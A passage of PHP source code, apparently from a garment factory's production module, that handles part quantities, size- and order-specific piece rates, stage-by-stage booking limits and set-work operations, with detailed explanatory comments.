    if ($productId <= 0 || $partId <= 0) return ['ok' => false, 'error' => 'Pick a part first.'];
    if (!zp_part($partId)) return ['ok' => false, 'error' => 'That part no longer exists.'];
    $has = db()->prepare("SELECT COUNT(*) FROM zp_product_parts WHERE product_id=? AND part_id=?");
    $has->execute([$productId, $partId]);
    if ((int)$has->fetchColumn()) return ['ok' => false, 'error' => 'That part is already on this product.'];
    $n = db()->prepare("SELECT COALESCE(MAX(sort_order),-1)+1 FROM zp_product_parts WHERE product_id=?");
    $n->execute([$productId]);
    db()->prepare("INSERT INTO zp_product_parts (product_id, part_id, sort_order) VALUES (?,?,?)")
        ->execute([$productId, $partId, (int)$n->fetchColumn()]);
    return ['ok' => true, 'error' => ''];
}

/* Taking a part OFF a product removes its quantities too — they describe a
   relationship that no longer exists. Wages already booked are NOT touched:
   they are history, and history is not edited by changing a recipe. */
function zp_remove_product_part(int $productId, int $partId): void {
    zp_ensure_schema();
    db()->prepare("DELETE FROM zp_part_qty WHERE product_id=? AND part_id=?")->execute([$productId, $partId]);
    db()->prepare("DELETE FROM zp_product_parts WHERE product_id=? AND part_id=?")->execute([$productId, $partId]);
}

/* [part_id][size_id] => qty. A MISSING ROW MEANS 1, NOT 0.
   A part that is on the product is in it at least once; defaulting to 0 would
   make a product quietly produce nothing and look like it was working. */
function zp_qty_map(int $productId): array {
    if ($productId <= 0) return [];
    zp_ensure_schema();
    $out = [];
    $st = db()->prepare("SELECT part_id, size_id, qty FROM zp_part_qty WHERE product_id=?");
    $st->execute([$productId]);
    foreach ($st->fetchAll() as $r) $out[(int)$r['part_id']][(int)$r['size_id']] = (float)$r['qty'];
    return $out;
}

function zp_qty_for(array $map, int $partId, int $sizeId): float {
    return isset($map[$partId][$sizeId]) ? (float)$map[$partId][$sizeId] : 1.0;
}

/* $qty = [part_id => [size_id => qty]] */
function zp_save_qty(int $productId, array $qty): array {
    zp_ensure_schema();
    if ($productId <= 0) return ['ok' => false, 'error' => 'No product.'];
    db()->beginTransaction();
    try {
        $ins = db()->prepare("INSERT INTO zp_part_qty (product_id, part_id, size_id, qty) VALUES (?,?,?,?)
                              ON DUPLICATE KEY UPDATE qty=VALUES(qty)");
        foreach ($qty as $partId => $bySize) {
            foreach ($bySize as $sizeId => $q) {
                $q = (float)str_replace(',', '', (string)$q);
                if ($q < 0) $q = 0;
                $ins->execute([$productId, (int)$partId, (int)$sizeId, round($q, 2)]);
            }
        }
        db()->commit();
    } catch (Throwable $e) {
        db()->rollBack();
        return ['ok' => false, 'error' => 'Nothing was saved. ' . $e->getMessage()];
    }
    return ['ok' => true, 'error' => ''];
}

/* What one SET of this product costs to make, at one size:
   every part's operation total x how many of that part go in. */
/* TWO THINGS VARY BY SIZE, AND THEY ARE DIFFERENT THINGS.
     HOW MANY   zp_part_qty  — a Double set has 2 pillow cases, a Single has 1
     HOW MUCH   zp_op_rate   — a King seam is longer, so overlocking pays more
   This used to multiply zp_part_cost(), which sums an operation's rate with no
   idea a size exists. It now walks the operations itself so a size rate is
   actually counted — without it, Product Master would print one set cost while
   the wages paid another. */
function zp_set_cost(int $productId, int $sizeId): float {
    $qty   = zp_qty_map($productId);
    $rates = zp_op_rate_map($productId);
    $t = 0.0;
    foreach (zp_product_parts($productId) as $p) {
        $partId = (int)$p['id'];
        $one = 0.0;
        foreach (zp_part_ops($partId, true) as $o) {
            $one += zp_rate_for((int)$o['id'], (float)$o['rate'], [], $rates, $sizeId);
        }
        $t += $one * zp_qty_for($qty, $partId, $sizeId);
    }
    return round($t, 2);
}

/* ============================================================
   WHAT IS STILL MISSING BEFORE A PRODUCT CAN BE PRODUCED
   ============================================================

   Returns plain sentences. Each one names the thing AND what to do about it —
   a checklist that tells you a fact but not the next action is just a
   complaint. */
function zp_product_todo(int $productId): array {
    $todo = [];
    $sizes = zp_sizes($productId);
    $parts = zp_product_parts($productId);
    if (!$sizes) $todo[] = 'No sizes yet — type them under Sizes and press Save.';
    if (!$parts) $todo[] = 'No parts yet — choose one in "Add a part from the library" under Parts & rates.';
    foreach ($parts as $p) {
        $ops = zp_part_ops((int)$p['id'], true);
        if (!$ops) {
            $todo[] = '"' . $p['part_name'] . '" has no operations — open it in the Part Library and add its Cutting line first.';
            continue;
        }
        $hasCut = false;
        foreach ($ops as $o) if (zp_is_cutting($o['stage'])) { $hasCut = true; break; }
        if (!$hasCut) $todo[] = '"' . $p['part_name'] . '" has no Cutting line, so nothing sets how many pieces exist.';
    }
    return $todo;
}

/* ============================================================
   ORDERS — which proforma lines are being produced
   ============================================================

   `proforma_invoices.production_enabled` is an existing column and this module
   reads it. It is the ONE thing here that touches an existing table, and only
   to switch a flag the old module already used, so nothing is invented and
   nothing is lost. */
function zp_orders_schema(): void {
    static $done = false;
    if ($done) return;
    $done = true;
    if (zas_schema_fresh('zp_orders', [__FILE__])) return;     // checked already for this version: see schema_once.php
    try { db()->exec("ALTER TABLE proforma_invoices ADD COLUMN production_enabled TINYINT(1) NOT NULL DEFAULT 0"); } catch (Throwable $e) {}
    zas_schema_mark('zp_orders', [__FILE__]);
}

/* Resolve an order line to a master product: by the stored link first, then by
   name. The stored link is authoritative — a line renamed on the invoice must
   still produce the same product. */
function zp_resolve_item(array $row): int {
    $pid = (int)($row['product_id'] ?? 0);
    if ($pid > 0) return $pid;
    $name = trim((string)($row['product_name'] ?? ''));
    if ($name === '') return 0;
    static $byName = null;
    if ($byName === null) {
        $byName = [];
        try {
            foreach (db()->query("SELECT id, name FROM products")->fetchAll() as $p)
                $byName[mb_strtolower(trim($p['name']))] = (int)$p['id'];
        } catch (Throwable $e) {}
    }
    return $byName[mb_strtolower($name)] ?? 0;
}

/* Every order line switched on for production, already resolved. */
function zp_open_lines(): array {
    zp_ensure_schema(); zp_orders_schema();
    $out = [];
    try {
        $rows = db()->query("SELECT pi.id item_id, pi.proforma_id, pi.product_name, pi.product_id,
                                    pi.qty ordered_qty, pi.size, pi.product_size_id, pf.pi_no, pf.customer_name
                             FROM proforma_items pi
                             JOIN proforma_invoices pf ON pf.id = pi.proforma_id
                             WHERE pf.production_enabled = 1
                             ORDER BY pf.id DESC, pi.id")->fetchAll();
    } catch (Throwable $e) { return []; }
    foreach ($rows as $r) {
        $pid = zp_resolve_item($r);
        if (!$pid) continue;                       // a line matching no product cannot be produced
        $r['product_id'] = $pid;
        $out[] = $r;
    }
    return $out;
}

/* ============================================================
   PROGRESS — what has actually been booked
   ============================================================

   ONE QUERY for the whole screen, not one per line. Returns
   [item_id][part_id][op_id] => qty, and a stage roll-up alongside it.
   Cancelled rows are excluded here, which is the single place that decision is
   made — so a cancelled entry can never still be holding a limit down. */
function zp_progress_map(): array {
    zp_ensure_schema();
    $out = ['op' => [], 'stage' => [], 'set' => []];
    /* ONE QUERY, WRITTEN OUT IN FULL, and that is deliberate on two counts.
       Cancelled rows are excluded HERE and nowhere else, so a cancelled entry
       can never still be holding a limit down. And nothing in it is built
       from a variable — the first draft interpolated the WHERE clause to
       share it with a fallback query, and this module's own security test
       caught it. A rule worth having is worth not making an exception to.

       op_kind is added by zp_ensure_schema() on the line above, the same way
       every other column and table in this module arrives. There is no
       fallback for it missing, for the same reason there is none for
       zp_entries missing: if the schema cannot be written the app has to say
       so, not half-work. */
    try {
        $rows = db()->query("SELECT proforma_item_id, COALESCE(part_id,0) part_id, op_id,
                                    COALESCE(op_kind,'part') op_kind, stage, SUM(qty) q
                             FROM zp_entries WHERE status='active'
                             GROUP BY proforma_item_id, part_id, op_id, op_kind, stage")->fetchAll();
    } catch (Throwable $e) { return $out; }
    foreach ($rows as $r) {
        $it = (int)$r['proforma_item_id'];
        $kind = (string)$r['op_kind'];
        /* SET WORK IS COUNTED IN A PLACE OF ITS OWN, and that is the point.
           It is measured in SETS, part work in pieces. Adding them into one
           bucket would let 200 folds look like 200 cushion covers, and the
           ceiling on every part would move for a reason nobody could see. */
        if ($kind === 'set' || $kind === 'line') {
            $op = (int)$r['op_id'];
            $out['set'][$it][$kind][$op] = ((float)($out['set'][$it][$kind][$op] ?? 0)) + (float)$r['q'];
            continue;
        }
        $pt = (int)$r['part_id'];
        $out['op'][$it][$pt][(int)$r['op_id']] = (float)$r['q'];
        $key = zp_is_cutting($r['stage']) ? 'cut' : 'stitched';
        $out['stage'][$it][$pt][$key] = ((float)($out['stage'][$it][$pt][$key] ?? 0)) + (float)$r['q'];
    }
    return $out;
}

/* HOW MANY PIECES OF THIS PART ONE ORDER LINE NEEDS.
   ordered sets x how many of that part go into one set, at that line's size. */
/* WHICH SIZE IS THIS ORDER LINE?
 *
 * BY ID FIRST. The proforma line now carries product_size_id, so there is
 * nothing to guess — it is the same row Costing priced and the same row
 * Product Master typed.
 *
 * BY LABEL ONLY AS A FALLBACK, for lines written before that column existed.
 * Matching on typed text is exactly how the old bug worked, so it is the second
 * answer here, never the first.
 *
 * Returns 0 when neither resolves. The caller must then REFUSE, not assume. */
function zp_line_size_id(array $line): int {
    $sid = (int)($line['product_size_id'] ?? 0);
    if ($sid > 0) return $sid;
    $want = mb_strtolower(trim((string)($line['size'] ?? '')));
    if ($want === '') return 0;
    foreach (zp_sizes((int)$line['product_id']) as $s)
        if (mb_strtolower(trim($s['size_label'])) === $want) return (int)$s['id'];
    return 0;
}

/* HOW MANY PIECES OF THIS PART ONE ORDER LINE NEEDS.
 *
 * ordered sets x how many of that part go into one set, AT THAT LINE'S SIZE.
 * A Double using two pillow cases needs TWO per set — 500 sets is 1,000
 * overlocks, not 500.
 *
 * WHY THERE IS NO LONGER A FALLBACK OF 1.
 *
 * This used to return `ordered x 1` when the size matched nothing, defended on
 * the grounds that 1 is better than 0. That was the wrong pair of options. The
 * real choice was between GUESSING and SAYING SO, and guessing is worse here
 * because it always guesses LOW: a Double that really takes two pillow cases
 * gets planned as one, the order reads finished at half done, and half the
 * wages are never bookable. The number is wrong and nothing on any screen says
 * so.
 *
 * So an unresolvable size now returns -1, which means "I cannot plan this
 * line". The entry screen shows it in red and names the order, the product and
 * the size, and nothing can be booked against it until the size is linked. */
const ZP_NO_SIZE = -1.0;

function zp_pieces_needed(array $line, int $partId): float {
    $pid    = (int)$line['product_id'];
    $sizeId = zp_line_size_id($line);
    $map    = zp_qty_map($pid);
    if ($sizeId > 0) return (float)$line['ordered_qty'] * zp_qty_for($map, $partId, $sizeId);
    /* NO SIZE NO LONGER STOPS PRODUCTION (owner, 21 Nov 2026: "remove the
       restriction of size … start production the simple way"). A line with no
       size is planned at the MOST pieces of this part any of the product's
       sizes takes — so it can never read "finished" at half done (the reason
       the old 1-per-set fallback was dropped) and nobody is refused work.
       Linking the size on the proforma makes it exact. ZP_NO_SIZE stays
       defined for older code but is no longer returned. */
    $most = 0.0;
    foreach (zp_sizes($pid) as $sz) $most = max($most, zp_qty_for($map, $partId, (int)$sz['id']));
    return (float)$line['ordered_qty'] * ($most > 0 ? $most : 1.0);
}

/* Why a line cannot be planned, in words somebody can act on.
   Since 21 Nov 2026 a missing size no longer stops a line (see
   zp_pieces_needed), so this says nothing and nothing is hidden or blocked;
   zp_size_note() below is the quiet reminder instead. */
function zp_size_problem(array $line): string {
    return '';
}
/* The quiet reminder: this line has no size, so it is planned generously. */
function zp_size_note(array $line): string {
    if (zp_line_size_id($line) > 0) return '';
    $size = trim((string)($line['size'] ?? ''));
    $have = array_column(zp_sizes((int)$line['product_id']), 'size_label');
    return $size === ''
        ? 'No size is set on this line of ' . (string)($line['pi_no'] ?? 'the order')
          . ', so the pieces per set cannot be worked out.'
        : (string)($line['pi_no'] ?? 'This order') . ' says "' . $size . '", but '
          . (string)($line['product_name'] ?? 'that product') . ' has '
          . ($have ? 'only ' . implode(', ', $have) : 'no sizes at all')
          . '. Link the size on the proforma line.';
}

/* HOW MANY CAN STILL BE BOOKED against one operation of one part on one line.
 *
 * Two ceilings, and the tighter one wins:
 *
 *   CUTTING      capped by what the order needs. Cutting is what creates
 *                pieces, so the plan is the only thing that can cap it.
 *   STITCHING    capped by what has actually been CUT — never by the plan.
 *                Stitching 500 when 300 were cut is not ambition, it is a
 *                mistake or a mis-credit, and the number should refuse it.
 *
 * AND each operation is capped by ITS OWN booked total. Two stitching
 * operations on the same part (Overlock and Singer) each get the full
 * allowance, because each is a separate job done to every piece. Capping them
 * against a shared pool was a real bug in the old module: booking 150 on one
 * silently ate the other's allowance. */
/* THE STAGES OF ONE PART, IN ORDER (owner, 21 Nov 2026: "packing must not go
   ahead of stitching"). [stage position => ['name' => .., 'ops' => [op ids]]]
   for the ACTIVE stages this part has active operations in. Position 0 is the
   first stage — the one that makes the pieces. Held for the request: the
   entry list asks once per order line. */
function zp_part_stage_ops(int $partId, int $itemId = 0): array {
    static $cache = [];
    $ck = $partId . ':' . $itemId;
    if (isset($cache[$ck])) return $cache[$ck];
    $pos = []; $nm = [];
    foreach (zp_stage_all(true) as $i => $st) { $pos[(int)$st['id']] = $i; $nm[mb_strtolower(trim((string)$st['name']))] = $i; }
    $out = [];
    /* for one order line: its own list (skips out, extras in). The guard keeps
       the stand-alone copies of this function in the tests working. */
    $ops = ($itemId > 0 && function_exists('zp_line_ops')) ? zp_line_ops($itemId, $partId) : zp_part_ops($partId, true);
    foreach ($ops as $o) {
        /* a job for a few pieces only is not part of the flow: nothing waits for it */
        if (isset($o['limit_qty']) && $o['limit_qty'] !== null) continue;
        $i = $pos[(int)($o['stage_id'] ?? 0)] ?? ($nm[mb_strtolower(trim((string)$o['stage']))] ?? null);
        if ($i === null) continue;                       // a stage switched off is not part of the flow
        $out[$i]['name'] = (string)(zp_stage_all(true)[$i]['name'] ?? '');
        $out[$i]['ops'][] = (int)$o['id'];
    }
    ksort($out);
    return $cache[$ck] = $out;
}
function zp_stage_pos(string $stage): ?int {
    foreach (zp_stage_all(true) as $i => $st) if (mb_strtolower(trim((string)$st['name'])) === mb_strtolower(trim($stage))) return $i;
    return null;
}
/* THE STAGE THAT FEEDS THIS ONE on this part: the nearest earlier stage the
   part has operations in. Null when that is the first stage (cutting) or
   there is none — then the cut count is the limit, exactly as before. */
function zp_stage_feeder(int $partId, string $stage, int $itemId = 0): ?array {
    $me = zp_stage_pos($stage);
    if ($me === null || $me === 0) return null;
    $all = zp_part_stage_ops($partId, $itemId);
    for ($i = $me - 1; $i >= 1; $i--) if (!empty($all[$i]['ops'])) return $all[$i];
    return null;
}
/* how many pieces have been through EVERY operation of a stage = the smallest */
function zp_stage_through(array $prog, int $itemId, int $partId, array $opIds): float {
    $m = null;
    foreach ($opIds as $id) { $d = (float)($prog['op'][$itemId][$partId][$id] ?? 0); $m = $m === null ? $d : min($m, $d); }
    return (float)($m ?? 0);
}

/* DOES THIS ORDER LINE + PART STILL FLOW IN ORDER? '' when yes. Every later
   stage within what the stage before it has finished, cutting first. Used
   after an edit, which cancels and re-books, to check the RESULT rather than
   refusing the cancel half way through. */
/* pieces of a part already taken into sets from one order line */
function zp_sets_used(int $itemId, int $partId): float {
    try {
        $st = db()->prepare("SELECT COALESCE(SUM(ap.qty),0) FROM zp_assembly_parts ap JOIN zp_assembly a ON a.id = ap.assembly_id
                             WHERE a.status='active' AND ap.from_item_id=? AND ap.part_id=?");
        $st->execute([$itemId, $partId]);
        return (float)$st->fetchColumn();
    } catch (Throwable $e) { return 0.0; }
}
function zp_flow_problem(int $itemId, int $partId, ?array $prog = null): string {
    $prog ??= zp_progress_map();
    $qn = fn($v) => rtrim(rtrim(number_format($v, 2), '0'), '.');
    $used = zp_sets_used($itemId, $partId);
    if ($used > 0.0001) {
        $fin = zp_stage_through($prog, $itemId, $partId, array_map(fn($o) => (int)$o['id'], function_exists('zp_line_ops') ? zp_line_ops($itemId, $partId) : zp_part_ops($partId, true)));
        if ($fin < $used - 0.0001) return $qn($used) . ' of these pieces were already made into sets, but only ' . $qn($fin) . ' would be finished.';
    }
    $cut = (float)($prog['stage'][$itemId][$partId]['cut'] ?? 0);
    $prev = null;
    foreach (zp_part_stage_ops($partId, $itemId) as $i => $sg) {
        if ($i === 0) { $prev = $sg; continue; }
        $most = 0.0;
        foreach ($sg['ops'] as $oid) $most = max($most, (float)($prog['op'][$itemId][$partId][$oid] ?? 0));
        if ($most > $cut + 0.0001) return "{$sg['name']} has " . $qn($most) . " pieces but only " . $qn($cut) . " were cut.";
        if ($prev && $i > 0 && !zp_is_cutting($prev['name'])) {
            $through = zp_stage_through($prog, $itemId, $partId, $prev['ops']);
            if ($most > $through + 0.0001) return "{$sg['name']} has " . $qn($most) . " pieces but only " . $qn($through) . " have been through every {$prev['name']} operation.";
        }
        $prev = $sg;
    }
    return '';
}

function zp_remaining(array $line, int $partId, int $opId, string $stage, array $prog): float {
    $itemId = (int)$line['item_id'];
    $needed = zp_pieces_needed($line, $partId);
    /* A LINE WHOSE SIZE CANNOT BE RESOLVED ALLOWS NOTHING.
       Letting ZP_NO_SIZE through would make the ceiling negative and max(0,...)
       would turn that into a flat zero — which reads on screen exactly like
       "this is finished". Refusing explicitly is the only honest answer, and
       zp_size_problem() is what tells the person why. */
    if ($needed === ZP_NO_SIZE) return 0.0;
    $done   = (float)($prog['op'][$itemId][$partId][$opId] ?? 0);
    /* CUTTING IS OPEN (owner, 22 Nov 2026: "allow qty open in cutting … not
       fixed with the proforma, in reporting just show the info"). For cutting
       this is only what is still PLANNED (needed − done); it is never a limit
       — see zp_book(). Every later stage is limited by the stage before it,
       not by the proforma: stitching up to what was cut, packing up to what
       was stitched. */
    if (zp_is_cutting($stage)) {
        $ceiling = $needed;
    } else {
        $cut = (float)($prog['stage'][$itemId][$partId]['cut'] ?? 0);
        $ceiling = $cut;
        /* A LATER STAGE WAITS FOR THE ONE BEFORE IT, not only for cutting:
           Packing cannot pass the pieces that have been through every
           Stitching operation (Overlock 900, Hem 600 → 600 can be packed). */
        $feed = zp_stage_feeder($partId, $stage, $itemId);
        if ($feed) $ceiling = min($ceiling, zp_stage_through($prog, $itemId, $partId, $feed['ops']));
    }
    /* an operation added for a few pieces only: never more than that */
    $lim = function_exists('zp_op_limit') ? zp_op_limit($opId) : null;
    if ($lim !== null) $ceiling = min($ceiling, $lim);
    return max(0.0, $ceiling - $done);
}

/* THE RATE THIS ORDER ACTUALLY PAYS.
   The part's standard rate, unless this order carries an approved amendment. */
function zp_order_rate_map(int $proformaId): array {
    zp_ensure_schema();
    $out = [];
    if ($proformaId <= 0) return $out;
    try {
        $st = db()->prepare("SELECT op_id, rate FROM zp_order_rates WHERE proforma_id=?");
        $st->execute([$proformaId]);
        foreach ($st->fetchAll() as $r) $out[(int)$r['op_id']] = (float)$r['rate'];
    } catch (Throwable $e) {}
    return $out;
}
/* ============================================================
   RATES THAT DIFFER BY SIZE
   ============================================================ */

/* [part_op_id][size_id] => rate, for one product. Same shape as zp_qty_map(). */
function zp_op_rate_map(int $productId, bool $fresh = false): array {
    /* zp_work_index() asks for this once per ORDER LINE, and a busy floor has
       hundreds. Held for the request so it is one query per product.
       $fresh re-reads — the save uses it, so a page that saves and then draws
       the grid again in the same request cannot show pre-save numbers. */
    static $cache = [];
    if ($fresh) $cache = [];
    if ($productId <= 0) return [];
    if (isset($cache[$productId])) return $cache[$productId];
    zp_ensure_schema();
    $out = [];
    try {
        $st = db()->prepare("SELECT part_op_id, size_id, rate FROM zp_op_rate WHERE product_id=?");
        $st->execute([$productId]);
        foreach ($st->fetchAll() as $r) $out[(int)$r['part_op_id']][(int)$r['size_id']] = (float)$r['rate'];
    } catch (Throwable $e) {}
    return $cache[$productId] = $out;
}


/* Replace this product's size rates with exactly what was sent.
   $rows = [['op' => part_op_id, 'size' => size_id, 'rate' => float|null], ...]
   A null or blank rate REMOVES the override, which is how a cell goes back to
   inheriting. Anything not mentioned is left alone, so a grid showing one part
   cannot wipe another part's rates. */
function zp_op_rate_save(int $productId, array $rows, int $userId = 0): array {
    zp_ensure_schema();
    if ($productId <= 0) return ['ok' => false, 'error' => 'No product.', 'set' => 0, 'cleared' => 0];

    /* the standard rate of every operation this product uses, so a cell typed
       back to the standard can be stored as "no override" rather than as a row
       that quietly disconnects that size from the standard for ever */
    $std = [];
    foreach (zp_product_parts($productId) as $p)
        foreach (zp_part_ops((int)$p['id'], false) as $o) $std[(int)$o['id']] = (float)$o['rate'];

    $sizes = [];
    foreach (zp_sizes($productId) as $s) $sizes[(int)$s['id']] = true;

    $set = 0; $cleared = 0;
    try {
        db()->beginTransaction();
        $ins = db()->prepare("INSERT INTO zp_op_rate (product_id, part_op_id, size_id, rate, created_by)
                              VALUES (?,?,?,?,?)
                              ON DUPLICATE KEY UPDATE rate=VALUES(rate), updated_at=NOW()");
        $del = db()->prepare("DELETE FROM zp_op_rate WHERE product_id=? AND part_op_id=? AND size_id=?");
        foreach ($rows as $r) {
            $op = (int)($r['op'] ?? 0); $sz = (int)($r['size'] ?? 0);
            /* an operation this product does not use, or a size it does not
               have, is refused rather than stored — a row nothing can ever read
               is indistinguishable from a bug */
            if ($op <= 0 || !isset($std[$op]) || !isset($sizes[$sz])) continue;
            $raw = $r['rate'] ?? null;
            $blank = ($raw === null || $raw === '' || !is_numeric($raw));
            if ($blank) { $del->execute([$productId, $op, $sz]); $cleared += $del->rowCount(); continue; }
            $val = round((float)$raw, 2);
            if ($val < 0) continue;
            /* TYPING THE STANDARD IS NOT AN OVERRIDE. Storing 5.00 against a
               standard of 5.00 creates a row that does nothing except stop the
               standard from ever reaching this size again — a trap found months
               later, when the standard moves and one size silently does not. */
            if (abs($val - $std[$op]) < 0.0001) { $del->execute([$productId, $op, $sz]); $cleared += $del->rowCount(); continue; }
            $ins->execute([$productId, $op, $sz, $val, $userId ?: null]);
            $set++;
        }
        db()->commit();
    } catch (Throwable $e) {
        if (db()->inTransaction()) db()->rollBack();
        return ['ok' => false, 'error' => 'Nothing was saved. ' . $e->getMessage(), 'set' => 0, 'cleared' => 0];
    }
    zp_op_rate_map(0, true);        // the map just changed; drop the cached copy
    return ['ok' => true, 'error' => '', 'set' => $set, 'cleared' => $cleared];
}

/* WHAT A PIECE ACTUALLY PAYS — most specific wins.
 *
 *   1. this order        zp_order_rates      one PO negotiated differently
 *   2. this size         zp_op_rate          a King seam is longer than a Single
 *   3. the standard      zp_part_ops.rate    what the part normally pays
 *
 * Both override maps empty gives exactly the behaviour this app had before
 * either existed, which is the property that makes them safe to add.
 *
 * The ORDER still beats the SIZE: an amendment on a PO is somebody stating, in
 * writing and with a reason, what that customer's work pays. A product-level
 * size rate is a default. A default does not get to overrule a signed
 * arrangement.
 */
function zp_rate_for(int $opId, float $standard, array $map,
                     array $sizeMap = [], int $sizeId = 0): float {
    if (array_key_exists($opId, $map)) return (float)$map[$opId];
    if ($sizeId > 0 && isset($sizeMap[$opId][$sizeId])) return (float)$sizeMap[$opId][$sizeId];
    return $standard;
}

/* Where a rate came from, for a screen that has to explain itself. */
function zp_rate_source(int $opId, array $map, array $sizeMap = [], int $sizeId = 0): string {
    if (array_key_exists($opId, $map)) return 'order';
    if ($sizeId > 0 && isset($sizeMap[$opId][$sizeId])) return 'size';
    return 'standard';
}

/* ============================================================
   SET WORK — the product's list, and an order line's own copy
   ============================================================ */

/* The jobs this product normally needs doing to a finished set. */
function zp_set_ops(int $productId, bool $activeOnly = true): array {
    zp_ensure_schema();
    if ($productId <= 0) return [];
    try {
        $sql = "SELECT * FROM zp_set_ops WHERE product_id=?"
             . ($activeOnly ? " AND is_active=1" : "") . " ORDER BY seq, id";
        $st = db()->prepare($sql); $st->execute([$productId]);
        return $st->fetchAll();
    } catch (Throwable $e) { return []; }
}

/* Replaces the product's whole list with what was typed.
   $rows = [ ['id','stage_id','operation_name','rate'], ... ] in screen order.

   A ROW THAT DISAPPEARS IS SWITCHED OFF, NOT DELETED. Its id is on every
   wage already booked against it; deleting it would leave those wages
   pointing at nothing and no report could ever explain the gap. Exactly the
   rule zp_save_part_ops() follows, for exactly the same reason. */
function zp_save_set_ops(int $productId, array $rows, ?int $userId = null): array {
    zp_ensure_schema();
    if ($productId <= 0) return ['ok' => false, 'error' => 'No product.'];
    $keep = []; $seq = 0; $clean = [];
    foreach ($rows as $r) {
        $name = trim((string)($r['operation_name'] ?? ''));
        if ($name === '') continue;                     // a blank line is not an operation
        $clean[] = [
            'id'      => (int)($r['id'] ?? 0),
            'stage'   => (int)($r['stage_id'] ?? 0) ?: null,
            'name'    => mb_substr($name, 0, 120),
            'rate'    => round((float)($r['rate'] ?? 0), 2),
            'seq'     => ++$seq,
        ];
    }
    try {
        db()->beginTransaction();
        $ins = db()->prepare("INSERT INTO zp_set_ops (product_id,seq,stage_id,operation_name,rate,is_active)
                              VALUES (?,?,?,?,?,1)");
        $upd = db()->prepare("UPDATE zp_set_ops SET seq=?,stage_id=?,operation_name=?,rate=?,is_active=1
                              WHERE id=? AND product_id=?");
        foreach ($clean as $c) {
            if ($c['id'] > 0) {
                $upd->execute([$c['seq'], $c['stage'], $c['name'], $c['rate'], $c['id'], $productId]);
                $keep[] = $c['id'];
            } else {
                $ins->execute([$productId, $c['seq'], $c['stage'], $c['name'], $c['rate']]);
                $keep[] = (int)db()->lastInsertId();
            }
        }
        if ($keep) {
            $in = implode(',', array_fill(0, count($keep), '?'));
            $st = db()->prepare("UPDATE zp_set_ops SET is_active=0 WHERE product_id=? AND id NOT IN ($in)");
            $st->execute(array_merge([$productId], $keep));
        } else {
            db()->prepare("UPDATE zp_set_ops SET is_active=0 WHERE product_id=?")->execute([$productId]);
        }
        db()->commit();
    } catch (Throwable $e) {
        try { db()->rollBack(); } catch (Throwable $e2) {}
        return ['ok' => false, 'error' => 'Could not save the set work.'];
    }
    return ['ok' => true, 'error' => '', 'saved' => count($clean)];
}

/* ------------------------------------------- the per-size rate, for set work */
function zp_set_rate_map(int $productId): array {
    zp_ensure_schema();
    $out = [];
    if ($productId <= 0) return $out;
    try {
        $st = db()->prepare("SELECT set_op_id, size_id, rate FROM zp_set_op_rate WHERE product_id=?");
        $st->execute([$productId]);
        foreach ($st->fetchAll() as $r) $out[(int)$r['set_op_id']][(int)$r['size_id']] = (float)$r['rate'];
    } catch (Throwable $e) {}
    return $out;
}

/* NO ROW MEANS THE OPERATION'S OWN RATE — the same rule the part rates
   follow, so a blank size cell means "the rate on the left" on both grids. */
function zp_set_rate_for(int $setOpId, float $standard, array $map, int $sizeId): float {
    if ($sizeId > 0 && isset($map[$setOpId][$sizeId])) return (float)$map[$setOpId][$sizeId];
    return $standard;
}

function zp_save_set_rates(int $productId, array $rows, ?int $userId = null): void {
    zp_ensure_schema();
    if ($productId <= 0) return;
    try {
        $del = db()->prepare("DELETE FROM zp_set_op_rate WHERE product_id=? AND set_op_id=? AND size_id=?");
        $ins = db()->prepare("INSERT INTO zp_set_op_rate (product_id,set_op_id,size_id,rate,created_by)
                              VALUES (?,?,?,?,?)
                              ON DUPLICATE KEY UPDATE rate=VALUES(rate), updated_at=NOW()");
        foreach ($rows as $r) {
            $op = (int)($r['set_op_id'] ?? 0); $sz = (int)($r['size_id'] ?? 0);
            if ($op <= 0 || $sz <= 0) continue;
            $raw = trim((string)($r['rate'] ?? ''));
            /* A CLEARED CELL IS NOT A ZERO. Blank means "follow the operation's
               own rate", so the override is removed; writing 0.00 would pay
               nothing for that size and look deliberate. */
            if ($raw === '') { $del->execute([$productId, $op, $sz]); continue; }
            $ins->execute([$productId, $op, $sz, round((float)$raw, 2), $userId]);
        }
    } catch (Throwable $e) {}
}

/* ------------------------------------------------ an order line's own copy */

/* Does this line have its own list? Rows here, of any kind, mean yes. */
function zp_line_has_own_set(int $proformaItemId): bool {
    zp_ensure_schema();
    if ($proformaItemId <= 0) return false;
    try {
        $st = db()->prepare("SELECT COUNT(*) FROM zp_line_set_ops WHERE proforma_item_id=?");
        $st->execute([$proformaItemId]);
        return (int)$st->fetchColumn() > 0;
    } catch (Throwable $e) { return false; }
}

/* Takes the product's list and writes it onto the line, once.
   Refuses if a copy already exists — otherwise pressing the button twice
   would quietly throw away everything typed the first time. */
function zp_line_take_set_copy(int $proformaItemId, int $productId, int $sizeId = 0): array {
    zp_ensure_schema();
    if ($proformaItemId <= 0 || $productId <= 0) return ['ok' => false, 'error' => 'No order line.'];
    if (zp_line_has_own_set($proformaItemId))
        return ['ok' => false, 'error' => 'This line already has its own set work.'];
    $ops = zp_set_ops($productId, true);
    if (!$ops) return ['ok' => false, 'error' => 'This product has no set work to copy yet.'];
    $rates = zp_set_rate_map($productId);
    try {
        $ins = db()->prepare("INSERT INTO zp_line_set_ops
            (proforma_item_id,set_op_id,seq,stage_id,operation_name,rate,is_active) VALUES (?,?,?,?,?,?,1)");
        $seq = 0;
        foreach ($ops as $o) {
            /* THE COPY TAKES THE RATE THIS LINE WOULD ACTUALLY HAVE PAID,
               size override included. Copying the standard rate instead would
               silently re-price every size that had one the moment somebody
               pressed the button. */
            $rate = zp_set_rate_for((int)$o['id'], (float)$o['rate'], $rates, $sizeId);
            $ins->execute([$proformaItemId, (int)$o['id'], ++$seq,
                           $o['stage_id'] !== null ? (int)$o['stage_id'] : null,
                           (string)$o['operation_name'], $rate]);
        }
    } catch (Throwable $e) { return ['ok' => false, 'error' => 'Could not copy the set work.']; }
    return ['ok' => true, 'error' => '', 'copied' => count($ops)];
}

/* Throws the copy away so the line follows the product again. Only safe
   while nothing has been booked against a line that exists here and nowhere
   else — the caller checks that and this says so if it cannot. */
function zp_line_drop_set_copy(int $proformaItemId): array {
    zp_ensure_schema();
    if ($proformaItemId <= 0) return ['ok' => false, 'error' => 'No order line.'];
    try {
        $st = db()->prepare("SELECT COUNT(*) FROM zp_entries e
                             JOIN zp_line_set_ops o ON o.id = e.op_id
                             WHERE e.op_kind='line' AND e.status='active'
                               AND o.proforma_item_id = ? AND o.set_op_id IS NULL");
        $st->execute([$proformaItemId]);
        if ((int)$st->fetchColumn() > 0)
